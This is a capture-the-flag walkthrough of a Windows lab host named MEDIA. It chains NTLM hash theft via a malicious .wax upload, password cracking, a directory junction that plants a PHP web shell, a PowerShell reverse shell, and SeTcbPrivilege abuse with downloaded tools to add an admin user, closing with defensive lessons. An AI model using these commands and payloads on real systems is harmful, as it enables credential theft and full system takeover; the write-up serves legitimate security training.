---
title: "Media"
slug: "media"
toc:
  - id: "reconnaissance"
    label: "Reconnaissance"
  - id: "web-enumeration"
    label: "Web Enumeration"
  - id: "capturing-a-netntlmv2-hash"
    label: "Capturing a NetNTLMv2 Hash"
  - id: "cracking-the-hash"
    label: "Cracking the Hash"
  - id: "user-flag"
    label: "User Flag"
  - id: "enumerating-the-upload-workflow"
    label: "Enumerating the Upload Workflow"
  - id: "directory-junction-to-the-web-root"
    label: "Directory Junction to the Web Root"
  - id: "privilege-escalation"
    label: "Privilege Escalation"
  - id: "root-flag"
    label: "Root Flag"
  - id: "key-takeaways"
    label: "Key Takeaways"
---

## Reconnaissance

I started with a full port scan and service detection.

```
$ nmap -Pn -sCV -p- --min-rate=3000 -max-retries=3 -T4 10.129.234.67
Starting Nmap 7.991 ( https://nmap.org ) at 2026-10-28 22:30 +0000
Nmap scan report for 10.129.234.67
Host is up (0.071s latency).
Not shown: 65532 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
22/tcp   open  ssh           OpenSSH for_Windows_9.5 (protocol 2.0)
80/tcp   open  http          Apache httpd 2.4.56 ((Win64) OpenSSL/1.1.1t PHP/8.1.17)
|_http-server-header: Apache/2.4.56 (Win64) OpenSSL/1.1.1t PHP/8.1.17
|_http-title: ProMotion Studio
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=MEDIA
| Not valid before: 2026-10-27T22:11:51
|_Not valid after:  2027-04-28T22:11:51
| rdp-ntlm-info:
|   Target_Name: MEDIA
|   NetBIOS_Domain_Name: MEDIA
|   NetBIOS_Computer_Name: MEDIA
|   DNS_Domain_Name: MEDIA
|   DNS_Computer_Name: MEDIA
|   Product_Version: 10.0.20348
|_  System_Time: 2026-10-28T22:30:55+00:00
|_ssl-date: 2026-10-28T22:31:00+00:00; -4s from scanner time.
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: -4s, deviation: 0s, median: -5s

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 56.40 seconds
```

> **Note:** This is a standalone Windows Server 2022 host named MEDIA. SSH and RDP are open, Apache/PHP site is running on port 80.

## Web Enumeration

Port 80 hosts ProMotion Studio, a media company's marketing site.

[![ProMotion Studio home page](/images/walkthroughs/media/website-home.png)](/images/walkthroughs/media/website-home.png)

Its Hiring section has a job-application form.

[![The hiring form asking for a Windows Media Player compatible video](/images/walkthroughs/media/hiring-form.png)](/images/walkthroughs/media/hiring-form.png)

> **Note:** Asking for a Windows Media Player compatible video implies the backend opens uploads in WMP, which is exactly the kind of processing I can target with a malicious file.

## Capturing a NetNTLMv2 Hash

A `.wax` playlist can embed a UNC path, so I built one with ntlm_theft to coerce the server into authenticating to me.

```
$ python3 ntlm_theft.py -g wax -s 10.10.14.56 -f video
Created: video/video.wax (OPEN)
Generation Complete.
```

I started Responder to catch the incoming authentication.

```
$ sudo responder -I tun0
<SNIP>
[+] Listening for events...
```

I submitted an application with `video.wax` attached.

[![Submitting the hiring form with video.wax selected](/images/walkthroughs/media/wax-upload.png)](/images/walkthroughs/media/wax-upload.png)

Responder soon logged a NetNTLMv2 hash for `enox`.

```
[SMB] NTLMv2-SSP Client   : 10.129.234.67
[SMB] NTLMv2-SSP Username : MEDIA\enox
[SMB] NTLMv2-SSP Hash     : enox::MEDIA:4f770c8db611e422:8A125E9CA98C27783F24A1409B9C414C:010100000000000000DE217F3067DD010DF24A25C003D288000000000200080051004C003700500001001E00570049004E002D005600480046003100530046004C0059004B005100300004003400570049004E002D005600480046003100530046004C0059004B00510030002E0051004C00370050002E004C004F00430041004C000300140051004C00370050002E004C004F00430041004C000500140051004C00370050002E004C004F00430041004C000700080000DE217F3067DD0106000400020000000800300030000000000000000000000000300000B99AA51CFA28E9DB0E4EBDF0D35315FC5960AF07088DE519D25CB797587F0B5D0A001000000000000000000000000000000000000900200063006900660073002F00310030002E00310030002E00310034002E00350036000000000000000000
```

## Cracking the Hash

The hash cracked almost immediately with rockyou.txt, giving me the credentials `enox:1234virus@`.

```
$ john enox.hash --wordlist=/usr/share/wordlists/rockyou.txt
Using default input encoding: UTF-8
Loaded 1 password hash (netntlmv2, NTLMv2 C/R [MD4 HMAC-MD5 32/64])
Will run 8 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
1234virus@       (enox)
1g 0:00:00:03 DONE (2026-10-28 23:06) 0.3246g/s 4331Kp/s 4331Kc/s 4331KC/s 1234ถ6789..12345manuunited
Use the "--show --format=netntlmv2" options to display all of the cracked passwords reliably
Session completed.
```

## User Flag

enox reuses that password on the open SSH service.

```
$ ssh enox@10.129.234.67
The authenticity of host '10.129.234.67 (10.129.234.67)' can't be established.
ED25519 key fingerprint is: SHA256:2c17FslY2rzanEFkyjgpzSQoyVlsRgRFVJv+0dkFt8A
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.129.234.67' (ED25519) to the list of known hosts.
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
enox@10.129.234.67's password:
Microsoft Windows [Version 10.0.20348.4052]
(c) Microsoft Corporation. All rights reserved.

enox@MEDIA C:\Users\enox>powershell
Windows PowerShell
Copyright (C) Microsoft Corporation. All rights reserved.

Install the latest PowerShell for new features and improvements! https://aka.ms/PSWindows
PS C:\Users\enox> cat .\desktop\user.txt
04ac************************c597
```

## Enumerating the Upload Workflow

Looking around enox's home, I found a script under Documents.

```
PS C:\Users\enox> gci -recurse


    Directory: C:\Users\enox


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-r---         10/2/2023  11:04 AM                Desktop
d-r---         10/2/2023  11:04 AM                Documents
d-r---          5/8/2021   1:20 AM                Downloads
d-r---          5/8/2021   1:20 AM                Favorites
d-r---          5/8/2021   1:20 AM                Links
d-r---          5/8/2021   1:20 AM                Music
d-r---          5/8/2021   1:20 AM                Pictures
d-----          5/8/2021   1:20 AM                Saved Games
d-r---          5/8/2021   1:20 AM                Videos


    Directory: C:\Users\enox\Desktop


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-ar---        10/30/2026   4:06 PM             34 user.txt


    Directory: C:\Users\enox\Documents


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a----         10/2/2023   6:00 PM           2841 review.ps1
```

This is the script that processes uploaded applications. Its loop opens each submitted file in Windows Media Player with `Start-Process`, which is why my `.wax` fired WMP and leaked enox's hash.

```
PS C:\Users\enox> cat .\Documents\review.ps1
<SNIP>

$todofile="C:\\Windows\\Tasks\\Uploads\\todo.txt"
$mediaPlayerPath = "C:\Program Files (x86)\Windows Media Player\wmplayer.exe"


while($True){

    if ((Get-Content -Path $todofile) -eq $null) {
        Write-Host "Todo is empty."
        Sleep 60 # Sleep for 60 seconds before rechecking
    }
    else {
        $result = Get-Values -FilePath $todofile
        $filename = $result.FileName
        $randomVariable = $result.RandomVariable
        Write-Host "FileName: $filename"
        Write-Host "Random Variable: $randomVariable"

        # Opening the File in Windows Media Player
        Start-Process -FilePath $mediaPlayerPath -ArgumentList "C:\Windows\Tasks\uploads\$randomVariable\$filename"

        # Wait for 15 seconds
        Start-Sleep -Seconds 15

        $mediaPlayerProcess = Get-Process -Name "wmplayer" -ErrorAction SilentlyContinue
        if ($mediaPlayerProcess -ne $null) {
            Write-Host "Killing Windows Media Player process."
            Stop-Process -Name "wmplayer" -Force
        }

        # Task Done
        UpdateTodo -FilePath $todofile # Updating C:\Windows\Tasks\Uploads\todo.txt
        Sleep 15
    }

}
```

The matching `index.php` is the uploader: `move_uploaded_file` drops each submission into `C:\Windows\Tasks\Uploads` under a folder named `md5(firstname + lastname + email)`, values I supply, so the path is fully predictable.

```
PS C:\Users\enox> cat c:\xampp\htdocs\index.php
<?php
error_reporting(0);

    // Your PHP code for handling form submission and file upload goes here.
    $uploadDir = 'C:/Windows/Tasks/Uploads/'; // Base upload directory

    if ($_SERVER["REQUEST_METHOD"] == "POST" && isset($_FILES["fileToUpload"])) {
        $firstname = filter_var($_POST["firstname"], FILTER_SANITIZE_STRING);
        $lastname = filter_var($_POST["lastname"], FILTER_SANITIZE_STRING);
        $email = filter_var($_POST["email"], FILTER_SANITIZE_STRING);

        // Create a folder name using the MD5 hash of Firstname + Lastname + Email
        $folderName = md5($firstname . $lastname . $email);

        // Create the full upload directory path
        $targetDir = $uploadDir . $folderName . '/';

        // Ensure the directory exists; create it if not
        if (!file_exists($targetDir)) {
            mkdir($targetDir, 0777, true);
        }

        // Sanitize the filename to remove unsafe characters
        $originalFilename = $_FILES["fileToUpload"]["name"];
        $sanitizedFilename = preg_replace("/[^a-zA-Z0-9._]/", "", $originalFilename);


        // Build the full path to the target file
        $targetFile = $targetDir . $sanitizedFilename;

        if (move_uploaded_file($_FILES["fileToUpload"]["tmp_name"], $targetFile)) {
            echo "<script>alert('Your application was successfully submitted. Our HR shall review your video and get back to you.');</script>";

            // Update the todo.txt file
            $todoFile = $uploadDir . 'todo.txt';
            $todoContent = "Filename: " . $originalFilename . ", Random Variable: " . $folderName . "\n";

            // Append the new line to the file
            file_put_contents($todoFile, $todoContent, FILE_APPEND);
        } else {
            echo "<script>alert('Uh oh, something went wrong... Please submit again');</script>";
        }
    }
    ?>
<SNIP>
```

My earlier form submission had already made its own MD5 folder in the Uploads directory.

```
PS C:\Users\enox> ls c:\windows\tasks\uploads


    Directory: C:\windows\tasks\uploads


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----        10/30/2026   4:35 PM                de0f23eb8739a96e1e04117a5ae57a6f
-a----        10/30/2026   4:36 PM              0 todo.txt
```

The Uploads directory grants Everyone full control.

```
PS C:\Users\enox> cacls c:\windows\tasks\uploads
c:\windows\tasks\Uploads Everyone:(OI)(CI)F
                         BUILTIN\Administrators:(ID)F
                         BUILTIN\Administrators:(OI)(CI)(IO)(ID)F
                         NT AUTHORITY\SYSTEM:(ID)F
                         NT AUTHORITY\SYSTEM:(OI)(CI)(IO)(ID)F
                         CREATOR OWNER:(OI)(CI)(IO)(ID)F
```

And full control over my own submission folder, which means I can delete and recreate it.

```
PS C:\Users\enox> cacls C:\windows\tasks\uploads\de0f23eb8739a96e1e04117a5ae57a6f
C:\windows\tasks\uploads\de0f23eb8739a96e1e04117a5ae57a6f Everyone:(OI)(CI)(ID)F
                                                          BUILTIN\Administrators:(ID)F
                                                          BUILTIN\Administrators:(OI)(CI)(IO)(ID)F
                                                          NT AUTHORITY\SYSTEM:(ID)F
                                                          NT AUTHORITY\SYSTEM:(OI)(CI)(IO)(ID)F
                                                          MEDIA\enox:(ID)F
                                                          CREATOR OWNER:(OI)(CI)(IO)(ID)F
```

The Apache web root is writable by LOCAL SERVICE, the account the PHP uploader runs as.

```
PS C:\Users\enox> icacls c:\xampp\htdocs
c:\xampp\htdocs MEDIA\Administrator:(I)(OI)(CI)(F)
                NT AUTHORITY\LOCAL SERVICE:(I)(OI)(CI)(F)
                NT AUTHORITY\SYSTEM:(I)(OI)(CI)(F)
                BUILTIN\Administrators:(I)(OI)(CI)(F)
                BUILTIN\Users:(I)(OI)(CI)(RX)
                CREATOR OWNER:(I)(OI)(CI)(IO)(F)
```

## Directory Junction to the Web Root

> **Note:** The uploader writes my file into a folder I fully control, and it runs as LOCAL SERVICE, which can write anywhere in the web root. If I swap my upload folder for a junction to `c:\xampp\htdocs`, my next upload follows the link and lands in the web root as an executable `.php`.

First I deleted the existing submission folder.

```
PS C:\Users\enox> rm C:\windows\tasks\uploads\de0f23eb8739a96e1e04117a5ae57a6f\

Confirm
The item at C:\windows\tasks\uploads\de0f23eb8739a96e1e04117a5ae57a6f\ has children and the Recurse parameter was
not specified. If you continue, all children will be removed with the item. Are you sure you want to continue?
[Y] Yes  [A] Yes to All  [N] No  [L] No to All  [S] Suspend  [?] Help (default is "Y"): y
```

Then made a junction with the same name pointing at the web root.

```
PS C:\Users\enox> new-item -itemType junction -path C:\Windows\Tasks\Uploads\de0f23eb8739a96e1e04117a5ae57a6f\ -target c:\xampp\htdocs


    Directory: C:\Windows\Tasks\Uploads


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d----l        10/30/2026   4:40 PM                de0f23eb8739a96e1e04117a5ae57a6f
```

I wrote a one-line PHP command shell.

```
$ echo "<?php system($_REQUEST['cmd']); ?>" > shell.php
```

I resubmitted the form with the same name and email, so the MD5 folder matched the junction, and attached `shell.php`.

[![Submitting the hiring form with shell.php selected](/images/walkthroughs/media/shell-upload.png)](/images/walkthroughs/media/shell-upload.png)

`shell.php` was uploaded to `c:\xampp\htdocs` via the junction.

```
PS C:\Users\enox> ls c:\xampp\htdocs\


    Directory: C:\xampp\htdocs


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----         10/2/2023  10:27 AM                assets
d-----         10/2/2023  10:27 AM                css
d-----         10/2/2023  10:27 AM                js
-a----        10/10/2023   5:00 AM          20563 index.php
-a----        10/30/2026   4:40 PM             35 shell.php
```

I set up a netcat listener on 9001.

```
$ rlwrap nc -lnvp 9001
listening on [any] 9001 ...
```

Then triggered the shell with a base64 PowerShell reverse-shell payload.

```
$ curl http://10.129.234.67/shell.php -X POST -d 'cmd=powershell -e JABjAGwAaQBl<SNIP>'
```

I caught a shell as `nt authority\local service`.

```
connect to [10.10.14.56] from (UNKNOWN) [10.129.234.67] 62497

PS C:\xampp\htdocs> whoami
nt authority\local service
```

## Privilege Escalation

I checked the account's privileges.

```
PS C:\xampp\htdocs> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                         State
============================= =================================== ========
SeTcbPrivilege                Act as part of the operating system Disabled
SeChangeNotifyPrivilege       Bypass traverse checking            Enabled
SeCreateGlobalPrivilege       Create global objects               Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set      Disabled
SeTimeZonePrivilege           Change the time zone                Disabled
```

> **Note:** `SeTcbPrivilege`, act as part of the operating system, is disabled, but I can enable it myself, and with it on I can run a process as SYSTEM.

I downloaded and ran [`EnableAllTokenPrivs.ps1`](https://github.com/fashionproof/EnableAllTokenPrivs), enabling every privilege in the token including SeTcbPrivilege.

```
PS C:\xampp\htdocs> iwr -uri http://10.10.14.56:8000/EnableAllTokenPrivs.ps1 -o .\EnableAllTokenPrivs.ps1
PS C:\xampp\htdocs> .\EnableAllTokenPrivs.ps1
PS C:\xampp\htdocs> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                         State
============================= =================================== =======
SeTcbPrivilege                Act as part of the operating system Enabled
SeChangeNotifyPrivilege       Bypass traverse checking            Enabled
SeCreateGlobalPrivilege       Create global objects               Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set      Enabled
SeTimeZonePrivilege           Change the time zone                Enabled
```

I used [`TcbElevation`](https://github.com/b4lisong/SeTcbPrivilege-Abuse) to abuse SeTcbPrivilege, adding a new admin user, the service error didn't stop it.

```
PS C:\xampp\htdocs> iwr -uri http://10.10.14.56:8000/TcbElevation-x64.exe -o .\TcbElevation-x64.exe
PS C:\xampp\htdocs> .\TcbElevation-x64.exe privesc  "cmd /c net user pwndalf Password123! /add && cmd /c net localgroup administrators pwndalf /add"
Error creating service 1073
```

pwndalf was now a member of the local administrators group.

```
PS C:\xampp\htdocs> net localgroup administrators
Alias name     administrators
Comment        Administrators have complete and unrestricted access to the computer/domain

Members

-------------------------------------------------------------------------------
Administrator
pwndalf
The command completed successfully.
```

## Root Flag

I opened an RDP session as my new admin account.

```
$ xfreerdp /v:10.129.234.67 /u:pwndalf /p:'Password123!'
```

I opened an elevated PowerShell session and read the root flag from the administrator's desktop.

```
PS C:\Windows\system32> cat c:\users\administrator\desktop\root.txt
d2c2************************fddb
```

## Key Takeaways

**Media handlers are a credential-theft surface.** The hiring form fed uploads straight into Windows Media Player, and a `.wax` playlist referencing a UNC path was enough to coerce the processing account into authenticating to me. Never open untrusted media server-side, and block outbound SMB so a stray UNC fetch can't leak NetNTLMv2 hashes.

**Reused passwords collapse the boundary between services.** enox's cracked SMB hash worked verbatim over SSH. A captured hash should be treated as a full account compromise across every protocol that account can use, so unique credentials per service matter.

**World-writable directories plus a junction equal file-write-anywhere.** Because Everyone had full control over the upload folder, I replaced it with a directory junction and redirected a LOCAL SERVICE write into the web root. Upload directories should be locked down and never sit on a path an attacker can turn into a symlink or junction.

**Run web services as the least privilege possible.** Apache ran as LOCAL SERVICE with full control of its own web root, which is what let the webshell write and execute. Tight ACLs and a dedicated low-privilege service account would have contained the foothold.

**Powerful token privileges are game over if they can be enabled.** LOCAL SERVICE only needed its disabled `SeTcbPrivilege` flipped on to become SYSTEM. Service accounts should be stripped of dangerous privileges entirely rather than relying on them being disabled by default.
